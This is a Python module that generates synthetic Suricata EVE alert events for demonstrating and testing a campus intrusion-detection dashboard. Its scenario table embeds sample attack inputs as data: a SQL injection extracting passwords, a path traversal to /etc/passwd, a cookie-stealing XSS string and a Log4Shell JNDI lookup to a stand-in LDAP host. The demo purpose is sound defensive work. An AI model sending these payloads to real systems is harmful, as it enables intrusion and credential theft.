"""Writes realistic Suricata EVE JSON events for demonstrations and testing.

The events use the campus signatures from campus-local.rules, so the
dashboard can be shown (e.g. at a project defence) on a laptop with no
Suricata and no campus traffic. Output is clearly synthetic: it never
leaves the machine it is generated on."""

import json
import random
import time
from datetime import datetime, timedelta, timezone

from . import rulelint

# Suricata default classification.config: classtype -> (description, priority)
CLASSTYPES = {
    "attempted-admin": ("Attempted Administrator Privilege Gain", 1),
    "attempted-user": ("Attempted User Privilege Gain", 1),
    "web-application-attack": ("Web Application Attack", 1),
    "attempted-recon": ("Attempted Information Leak", 2),
    "network-scan": ("Detection of a Network Scan", 3),
    "social-engineering": ("Possible Social Engineering Attempted", 2),
    "policy-violation": ("Potential Corporate Privacy Violation", 1),
    "trojan-activity": ("A Network Trojan was detected", 1),
    "misc-activity": ("Misc activity", 3),
}

# RFC 5737 documentation ranges only - demo data never names real hosts.
EXTERNAL = ["203.0.113.45", "198.51.100.23", "203.0.113.99", "198.51.100.7", "203.0.113.172", "198.51.100.12"]
STUDENTS = ["10.60.%d.%d", "10.80.%d.%d"]
STAFF = ["10.20.%d.%d", "10.40.%d.%d"]

# sid -> function(rng) returning (src, sport, dst, dport, proto, app_proto, extra fields)
SCENARIOS = {
    1000001: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "192.0.2.10", 22, "TCP", None, {}),
    1000002: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "10.40.2.15", 3389, "TCP", None, {}),
    1000003: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "10.10.20.50", r.choice([80, 443, 22, 3306]), "TCP", None, {}),
    1000005: lambda r: (_ip(r, STUDENTS), None, "10.10.1.53", None, "ICMP", None, {}),
    1000010: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "192.0.2.10", 80, "TCP", "http",
                        {"http": {"hostname": "portal.campus.example", "url": "/results.php?matric=1' UNION SELECT username,password FROM users--",
                                  "http_method": "GET", "status": 200}}),
    1000012: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "192.0.2.11", 80, "TCP", "http",
                        {"http": {"hostname": "library.campus.example", "url": "/download.php?file=../../../../etc/passwd", "http_method": "GET"}}),
    1000013: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "192.0.2.10", 80, "TCP", "http",
                        {"http": {"hostname": "portal.campus.example", "url": "/search?q=<script>alert(document.cookie)</script>", "http_method": "GET"}}),
    1000014: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "10.10.20.50", 80, "TCP", "http",
                        {"http": {"hostname": "elearning.campus.example", "url": "/login/index.php", "http_method": "POST"}}),
    1000015: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "192.0.2.10", 80, "TCP", "http",
                        {"http": {"hostname": "portal.campus.example", "url": "/", "http_user_agent": "sqlmap/1.8.2#stable (https://sqlmap.org)"}}),
    1000020: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "10.10.20.51", 80, "TCP", "http",
                        {"http": {"hostname": "elearning.campus.example", "url": "/?x=${jndi:ldap://203.0.113.99:1389/a}", "http_method": "GET"}}),
    1000030: lambda r: (_ip(r, STAFF), r.randint(30000, 65000), "10.10.1.53", 53, "UDP", "dns",
                        {"dns": {"type": "request", "rrname": "univ-sso-login.example", "rrtype": "A"}}),
    1000031: lambda r: (_ip(r, STUDENTS), r.randint(30000, 65000), "198.51.100.153", 443, "TCP", "tls",
                        {"tls": {"sni": "portal-univ-verify.example", "version": "TLS 1.3"}}),
    1000033: lambda r: (_ip(r, STUDENTS), r.randint(30000, 65000), "10.10.1.53", 53, "UDP", "dns",
                        {"dns": {"type": "request", "rrname": "duckduckgogg42xjoc72x3sjasowoarfbgcmvfimaftt6twagswzczad.onion", "rrtype": "A"}}),
    1000040: lambda r: (_ip(r, STUDENTS), r.randint(30000, 65000), r.choice(EXTERNAL), 6881, "TCP", None, {}),
    1000041: lambda r: (_ip(r, ["10.50.%d.%d"]), r.randint(30000, 65000), "203.0.113.27", 3333, "TCP", None, {}),
    1000042: lambda r: (r.choice(EXTERNAL), r.randint(30000, 65000), "10.10.5.40", 445, "TCP", None, {}),
    1000044: lambda r: (_ip(r, STUDENTS), r.randint(30000, 65000), "198.51.100.34", 80, "TCP", "http",
                        {"http": {"hostname": "old-hostel-portal.example", "url": "/login", "http_method": "POST"}}),
}
# Relative frequency: scans and policy noise are common, real attacks rarer.
WEIGHTS = {1000001: 14, 1000002: 6, 1000003: 5, 1000005: 4, 1000010: 3, 1000012: 2, 1000013: 2,
           1000014: 3, 1000015: 3, 1000020: 1, 1000030: 2, 1000031: 1, 1000033: 3, 1000040: 12,
           1000041: 2, 1000042: 2, 1000044: 4}


def _ip(rng, patterns):
    return rng.choice(patterns) % (rng.randint(0, 40), rng.randint(2, 250))


def _ts(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f") + "+0000"


def load_signatures(rules_path):
    with open(rules_path, encoding="utf-8") as fh:
        rules, _ = rulelint.parse_file(fh.read())
    sigs = {}
    for rule in rules:
        if rule.enabled and rule.action == "alert" and rule.sid in SCENARIOS:
            classtype = rule.opt("classtype") or "misc-activity"
            desc, prio = CLASSTYPES.get(classtype, (classtype, 3))
            if rule.opt("priority"):
                prio = int(rule.opt("priority"))
            sigs[rule.sid] = {"msg": rule.msg, "rev": int(rule.opt("rev") or 1), "category": desc, "severity": prio}
    return sigs


def make_alert(rng, when, sid, sig, flow_id):
    src, sport, dst, dport, proto, app, extra = SCENARIOS[sid](rng)
    event = {
        "timestamp": _ts(when), "flow_id": flow_id, "in_iface": "ens1f0", "event_type": "alert",
        "src_ip": src, "dest_ip": dst, "proto": proto,
        "community_id": f"1:{rng.getrandbits(120):030x}"[:30] + "=",
        "alert": {"action": "allowed", "gid": 1, "signature_id": sid, "rev": sig["rev"],
                  "signature": sig["msg"], "category": sig["category"], "severity": sig["severity"]},
    }
    if sport is not None:
        event["src_port"], event["dest_port"] = sport, dport
    if app:
        event["app_proto"] = app
    event.update(extra)
    if "http" in extra:
        h = extra["http"]
        event["payload_printable"] = (f"{h.get('http_method', 'GET')} {h.get('url', '/')} HTTP/1.1\r\n"
                                      f"Host: {h.get('hostname', '')}\r\n"
                                      f"User-Agent: {h.get('http_user_agent', 'Mozilla/5.0')}\r\n\r\n")
    return event


def make_stats(when, packets, drops, rules_loaded):
    return {"timestamp": _ts(when), "event_type": "stats", "stats": {
        "uptime": 86400, "capture": {"kernel_packets": packets, "kernel_drops": drops},
        "decoder": {"pkts": packets}, "detect": {"engines": [{"id": 0, "rules_loaded": rules_loaded, "rules_failed": 0}]}}}


def generate(rules_path, count=400, hours=24, seed=None):
    """A spread of alerts over the last `hours`, oldest first, plus stats."""
    rng = random.Random(seed)
    sigs = load_signatures(rules_path)
    sids = [s for s in WEIGHTS if s in sigs]
    weights = [WEIGHTS[s] for s in sids]
    now = datetime.now(timezone.utc)
    events = []
    for i in range(count):
        when = now - timedelta(seconds=rng.uniform(0, hours * 3600))
        sid = rng.choices(sids, weights)[0]
        events.append(make_alert(rng, when, sid, sigs[sid], 10**15 + i))
    events.sort(key=lambda e: e["timestamp"])
    events.append(make_stats(now, 9_850_000_000, 4_100_000, 42_513))
    return events


def write(path, events):
    with open(path, "a", encoding="utf-8", newline="\n") as fh:
        for event in events:
            fh.write(json.dumps(event) + "\n")


def live(path, rules_path, per_minute=20, packets_per_tick=2_000_000):
    """Keep appending events like a running sensor does (Ctrl+C to stop)."""
    rng = random.Random()
    sigs = load_signatures(rules_path)
    sids = [s for s in WEIGHTS if s in sigs]
    weights = [WEIGHTS[s] for s in sids]
    packets, flow, last_stats = 0, 2 * 10**15, 0.0
    while True:
        now = datetime.now(timezone.utc)
        sid = rng.choices(sids, weights)[0]
        flow += 1
        batch = [make_alert(rng, now, sid, sigs[sid], flow)]
        if time.time() - last_stats > 30:
            packets += packets_per_tick * 30
            batch.append(make_stats(now, packets, packets // 4000, 42_513))
            last_stats = time.time()
        write(path, batch)
        time.sleep(60.0 / per_minute * rng.uniform(0.3, 1.7))
